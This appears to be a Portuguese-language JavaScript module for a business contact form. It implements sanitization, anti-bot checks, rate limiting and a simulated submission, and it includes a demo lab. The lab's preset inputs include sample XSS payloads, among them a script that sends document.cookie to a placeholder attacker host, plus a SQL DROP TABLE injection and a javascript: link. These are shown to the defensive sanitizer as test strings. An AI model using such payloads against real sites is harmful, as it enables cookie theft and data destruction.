'use strict';

/* ══════════════════════════════════════════════════════════════
   FORMULÁRIO EXECUTIVO — camada de segurança
   · sanitização estrita de toda entrada (anti-XSS / anti-injeção)
   · honeypot + armadilha de tempo (anti-bot)
   · rate-limiting em memória (nunca em storage)
   · higienização imediata do payload após o envio
   · proibido: innerHTML, outerHTML, eval, new Function,
     document.write, localStorage/sessionStorage com dados pessoais
   ══════════════════════════════════════════════════════════════ */

/* ── Sanitização ───────────────────────────────────────────── */
const RE_CONTROL = /[\u0000-\u001F\u007F-\u009F\u200B-\u200F\u2028\u2029\uFEFF]/g;
const RE_TAG = /<[^>]*>?/g;
const RE_TAG_PARTIAL = /<\/?[a-zA-Z][\s\S]*$/;
const RE_PROTOCOL = /(javascript|vbscript|data|file)\s*:/gi;
const RE_HANDLER = /on[a-z]+\s*=/gi;
const RE_DANGEROUS_CHARS = /[<>"'`\\]/g;
const RE_SQL = /(--|\/\*|\*\/|;|\/\*!)/g;

/**
 * Normaliza e higieniza texto vindo do usuário.
 * Remove marcação, protocolos executáveis, handlers inline,
 * caracteres de controle e sequências típicas de injeção.
 */
export function sanitizeText(raw, maxLength) {
  const limit = typeof maxLength === 'number' ? maxLength : 500;
  if (typeof raw !== 'string' || raw.length === 0) return '';
  let out = raw;
  try {
    out = out.normalize('NFKC');
  } catch (err) {
    /* normalize indisponível — segue com a string bruta */
  }
  out = out.replace(RE_TAG, ' ');
  out = out.replace(RE_TAG_PARTIAL, ' ');
  out = out.replace(RE_PROTOCOL, '');
  out = out.replace(RE_HANDLER, '');
  out = out.replace(RE_DANGEROUS_CHARS, '');
  out = out.replace(RE_SQL, ' ');
  out = out.replace(RE_CONTROL, ' ');
  out = out.replace(/[ \t]{2,}/g, ' ');
  out = out.replace(/\n{3,}/g, '\n\n');
  return out.trim().slice(0, limit);
}

/** Relatório do que a sanitização descartou — usado no laboratório. */
export function inspectText(raw) {
  const value = typeof raw === 'string' ? raw : '';
  const clean = sanitizeText(value, 240);
  const findings = [];
  const count = (re) => {
    const m = value.match(new RegExp(re.source, re.flags.includes('g') ? re.flags : re.flags + 'g'));
    return m ? m.length : 0;
  };
  const tags = count(RE_TAG);
  const handlers = count(RE_HANDLER);
  const protocols = count(RE_PROTOCOL);
  const chars = count(RE_DANGEROUS_CHARS);
  const sql = count(RE_SQL);
  const control = count(RE_CONTROL);
  if (tags) findings.push(tags + ' tag(s) HTML');
  if (handlers) findings.push(handlers + ' handler(s) inline');
  if (protocols) findings.push(protocols + ' protocolo(s) executável(is)');
  if (chars) findings.push(chars + ' caractere(s) reservado(s)');
  if (sql) findings.push(sql + ' sequência(s) de injeção');
  if (control) findings.push(control + ' caractere(s) de controle');
  return { clean, findings, blocked: findings.length > 0 };
}

/* ── Rate limiting (somente memória volátil) ───────────────── */
const WINDOW_MS = 10 * 60 * 1000;
const COOLDOWN_MS = 45 * 1000;
const MAX_PER_WINDOW = 3;
const attempts = [];
let lastSentAt = 0;

function rateStatus() {
  const now = Date.now();
  while (attempts.length && now - attempts[0] > WINDOW_MS) attempts.shift();
  const remaining = Math.max(0, MAX_PER_WINDOW - attempts.length);
  const cooldown = Math.max(0, COOLDOWN_MS - (now - lastSentAt));
  return { remaining, cooldown, blocked: remaining === 0 || cooldown > 0 };
}

/* ── Utilidades ────────────────────────────────────────────── */
function setText(el, value) {
  if (el) el.textContent = value;
}

function protocolNumber() {
  const year = new Date().getFullYear();
  let n = 0;
  if (window.crypto && window.crypto.getRandomValues) {
    const buf = new Uint32Array(1);
    window.crypto.getRandomValues(buf);
    n = buf[0] % 100000;
  } else {
    n = Math.floor(Math.random() * 100000);
  }
  return 'MSA-' + year + '-' + String(n).padStart(5, '0');
}

function digits(value) {
  return String(value || '').replace(/\D+/g, '');
}

function maskPhone(value) {
  let d = digits(value).slice(0, 13);
  if (d.startsWith('55') && d.length > 11) d = d.slice(2);
  d = d.slice(0, 11);
  if (d.length <= 2) return d.length ? '+55 (' + d : '';
  if (d.length <= 6) return '+55 (' + d.slice(0, 2) + ') ' + d.slice(2);
  if (d.length <= 10) return '+55 (' + d.slice(0, 2) + ') ' + d.slice(2, 6) + '-' + d.slice(6);
  return '+55 (' + d.slice(0, 2) + ') ' + d.slice(2, 7) + '-' + d.slice(7);
}

function maskCnpj(value) {
  const d = digits(value).slice(0, 14);
  let out = d.slice(0, 2);
  if (d.length > 2) out += '.' + d.slice(2, 5);
  if (d.length > 5) out += '.' + d.slice(5, 8);
  if (d.length > 8) out += '/' + d.slice(8, 12);
  if (d.length > 12) out += '-' + d.slice(12, 14);
  return out;
}

/* ── Regras de validação ───────────────────────────────────── */
const RULES = {
  nome: {
    max: 90,
    test: (v) => v.length >= 5 && /\s/.test(v),
    msg: 'Informe o nome completo (nome e sobrenome).',
  },
  empresa: { max: 120, test: (v) => v.length >= 2, msg: 'Informe a razão social ou nome fantasia.' },
  cargo: { max: 60, optional: true, test: () => true, msg: '' },
  cnpj: {
    max: 18,
    optional: true,
    test: (v) => digits(v).length === 0 || digits(v).length === 14,
    msg: 'CNPJ incompleto — informe os 14 dígitos ou deixe em branco.',
  },
  email: {
    max: 120,
    test: (v) => /^[^\s@]+@[^\s@]+\.[a-zA-Z]{2,}$/.test(v),
    msg: 'Informe um e-mail corporativo válido.',
  },
  telefone: {
    max: 19,
    test: (v) => digits(v).length >= 10,
    msg: 'Informe DDD e número com 10 ou 11 dígitos.',
  },
  area: { max: 40, test: (v) => v.length > 0, msg: 'Selecione a área de interesse.' },
  porte: { max: 10, optional: true, test: () => true, msg: '' },
  relato: {
    max: 1200,
    test: (v) => v.length >= 40,
    msg: 'Descreva o contexto com pelo menos 40 caracteres.',
  },
};

/* ── Inicialização ─────────────────────────────────────────── */
export function initSecureForm() {
  const form = document.getElementById('consultForm');
  if (!form) return;

  const receipt = document.getElementById('receipt');
  const status = document.getElementById('formStatus');
  const rateInfo = document.getElementById('rateInfo');
  const submitBtn = document.getElementById('submitBtn');
  const relatoCount = document.getElementById('relatoCount');
  const purgeLog = document.getElementById('purgeLog');
  const protocolOut = document.getElementById('protocolOut');
  const honeypot = document.getElementById('website');
  const mountedAt = Date.now();
  let attempted = false;

  const fields = {};
  Object.keys(RULES).forEach((name) => {
    fields[name] = form.querySelector('[name="' + name + '"]');
  });
  const consent = document.getElementById('consent');

  function errorEl(name) {
    return form.querySelector('[data-error-for="' + name + '"]');
  }

  function showError(name, message) {
    const input = fields[name];
    const box = errorEl(name);
    setText(box, message || '');
    if (input && input.parentElement) {
      input.parentElement.classList.toggle('has-error', Boolean(message));
      input.parentElement.classList.toggle('is-valid', !message && input.value.length > 0);
    }
  }

  function validateField(name) {
    const rule = RULES[name];
    const input = fields[name];
    if (!rule || !input) return true;
    const clean = sanitizeText(input.value, rule.max);
    if (!clean && rule.optional) {
      showError(name, '');
      return true;
    }
    if (!clean) {
      showError(name, rule.msg || 'Campo obrigatório.');
      return false;
    }
    if (!rule.test(clean)) {
      showError(name, rule.msg);
      return false;
    }
    showError(name, '');
    return true;
  }

  function updateRate() {
    const st = rateStatus();
    if (st.cooldown > 0) {
      setText(rateInfo, 'aguarde ' + Math.ceil(st.cooldown / 1000) + 's para novo envio');
    } else {
      setText(rateInfo, st.remaining + ' de ' + MAX_PER_WINDOW + ' envios disponíveis');
    }
    return st;
  }

  function setStatus(message, tone) {
    if (!status) return;
    setText(status, message);
    status.classList.remove('is-error', 'is-warn');
    if (tone) status.classList.add(tone);
  }

  /* máscaras e contadores */
  const phone = fields.telefone;
  if (phone) {
    phone.addEventListener('input', () => {
      const pos = phone.selectionStart === phone.value.length;
      phone.value = maskPhone(phone.value);
      if (pos) phone.selectionStart = phone.selectionEnd = phone.value.length;
    });
  }
  const cnpj = fields.cnpj;
  if (cnpj) {
    cnpj.addEventListener('input', () => {
      cnpj.value = maskCnpj(cnpj.value);
    });
  }
  const relato = fields.relato;
  if (relato && relatoCount) {
    relato.addEventListener('input', () => {
      setText(relatoCount, relato.value.length + ' / 1200');
    });
  }

  Object.keys(fields).forEach((name) => {
    const input = fields[name];
    if (!input) return;
    input.addEventListener('blur', () => {
      if (attempted || input.value) validateField(name);
    });
    input.addEventListener('input', () => {
      if (attempted) validateField(name);
    });
  });

  if (consent) {
    consent.addEventListener('change', () => {
      if (consent.checked) setText(errorEl('consent'), '');
    });
  }

  const resetBtn = document.getElementById('resetBtn');
  if (resetBtn) {
    resetBtn.addEventListener('click', () => {
      window.setTimeout(() => {
        Object.keys(fields).forEach((name) => showError(name, ''));
        setText(errorEl('consent'), '');
        setText(relatoCount, '0 / 1200');
        attempted = false;
        setStatus('Conexão segura · dados mantidos apenas em memória volátil', '');
      }, 0);
    });
  }

  function buildPurgeLog(entries) {
    if (!purgeLog) return;
    while (purgeLog.firstChild) purgeLog.removeChild(purgeLog.firstChild);
    entries.forEach((text, i) => {
      const li = document.createElement('li');
      li.textContent = text;
      li.style.animationDelay = 0.12 * i + 0.15 + 's';
      purgeLog.appendChild(li);
    });
  }

  form.addEventListener('submit', (ev) => {
    ev.preventDefault();
    attempted = true;

    /* 1. honeypot — humanos nunca preenchem este campo */
    if (honeypot && honeypot.value.trim() !== '') {
      setStatus('Envio bloqueado pelo filtro anti-automação.', 'is-error');
      return;
    }

    /* 2. armadilha de tempo — submissões instantâneas são robôs */
    if (Date.now() - mountedAt < 2500) {
      setStatus('Envio muito rápido. Revise os dados e tente novamente.', 'is-warn');
      return;
    }

    /* 3. rate limiting */
    const st = updateRate();
    if (st.blocked) {
      setStatus(
        st.cooldown > 0
          ? 'Limite de frequência atingido. Aguarde ' + Math.ceil(st.cooldown / 1000) + ' segundos.'
          : 'Limite de ' + MAX_PER_WINDOW + ' envios por 10 minutos atingido.',
        'is-error'
      );
      return;
    }

    /* 4. validação */
    let ok = true;
    Object.keys(RULES).forEach((name) => {
      if (!validateField(name)) ok = false;
    });
    if (consent && !consent.checked) {
      setText(errorEl('consent'), 'É necessário autorizar o tratamento dos dados para prosseguir.');
      ok = false;
    }
    if (!ok) {
      setStatus('Revise os campos destacados antes de enviar.', 'is-error');
      const firstError = form.querySelector('.has-error input, .has-error select, .has-error textarea');
      if (firstError) firstError.focus();
      return;
    }

    /* 5. montagem do payload já sanitizado */
    let payload = {};
    Object.keys(RULES).forEach((name) => {
      payload[name] = sanitizeText(fields[name] ? fields[name].value : '', RULES[name].max);
    });
    const urgency = form.querySelector('input[name="urgencia"]:checked');
    payload.urgencia = urgency ? sanitizeText(urgency.value, 20) : 'consultiva';
    payload.consentimento = true;

    if (submitBtn) {
      submitBtn.classList.add('is-loading');
      submitBtn.disabled = true;
      const label = submitBtn.querySelector('.btn__label');
      setText(label, 'Transmitindo…');
    }
    setStatus('Transmissão protegida em andamento…', '');

    /* 6. envio simulado — nenhum endpoint externo, nenhuma chave no cliente */
    window.setTimeout(() => {
      const protocolo = protocolNumber();
      const totalCampos = Object.keys(payload).length;

      /* 7. higienização imediata da memória */
      Object.keys(payload).forEach((key) => {
        payload[key] = null;
      });
      payload = null;
      form.reset();
      Object.keys(fields).forEach((name) => {
        const input = fields[name];
        if (input) input.value = '';
        showError(name, '');
      });
      if (consent) consent.checked = false;
      setText(errorEl('consent'), '');
      setText(relatoCount, '0 / 1200');

      attempts.push(Date.now());
      lastSentAt = Date.now();
      updateRate();

      setText(protocolOut, protocolo);
      buildPurgeLog([
        'payload sanitizado — ' + totalCampos + ' campos normalizados (NFKC)',
        'transmissão simulada concluída — nenhum endpoint externo chamado',
        'variáveis sobrescritas e liberadas da memória volátil',
        'localStorage / sessionStorage: 0 registros de dados pessoais',
        'protocolo gerado sem vínculo ao conteúdo do relato',
      ]);

      if (submitBtn) {
        submitBtn.classList.remove('is-loading');
        submitBtn.disabled = false;
        const label = submitBtn.querySelector('.btn__label');
        setText(label, 'Enviar solicitação');
      }

      form.hidden = true;
      if (receipt) {
        receipt.hidden = false;
        receipt.scrollIntoView({ behavior: 'smooth', block: 'center' });
      }
      attempted = false;
    }, 1450);
  });

  const newRequest = document.getElementById('newRequest');
  if (newRequest) {
    newRequest.addEventListener('click', () => {
      if (receipt) receipt.hidden = true;
      form.hidden = false;
      setStatus('Conexão segura · dados mantidos apenas em memória volátil', '');
      updateRate();
      const nome = fields.nome;
      if (nome) nome.focus();
    });
  }

  updateRate();
  window.setInterval(updateRate, 1000);
}

/* ── Laboratório de sanitização ────────────────────────────── */
export function initSanitizerLab() {
  const input = document.getElementById('labInput');
  const output = document.getElementById('labOutput');
  const report = document.getElementById('labReport');
  if (!input || !output || !report) return;

  const PRESETS = {
    xss: '<img src=x onerror=alert("xss")>Solicito reunião sobre ICMS',
    script: "<script>fetch('https://malicioso.example/'+document.cookie)<\/script>Contato urgente",
    sql: "Robert'); DROP TABLE clientes;-- consulta tributária",
    proto: '<a href="javascript:steal()">clique</a> proposta societária',
  };

  function render() {
    const result = inspectText(input.value);
    setText(output, result.clean || '(nenhum conteúdo utilizável após a sanitização)');
    if (result.blocked) {
      setText(report, 'neutralizado: ' + result.findings.join(' · '));
      report.classList.add('is-warn');
    } else if (result.clean) {
      setText(report, 'entrada limpa — nada a remover');
      report.classList.remove('is-warn');
    } else {
      setText(report, 'aguardando entrada');
      report.classList.remove('is-warn');
    }
  }

  input.addEventListener('input', render);
  document.querySelectorAll('[data-preset]').forEach((btn) => {
    btn.addEventListener('click', () => {
      const key = btn.getAttribute('data-preset');
      input.value = PRESETS[key] || '';
      render();
      input.focus();
    });
  });

  render();
}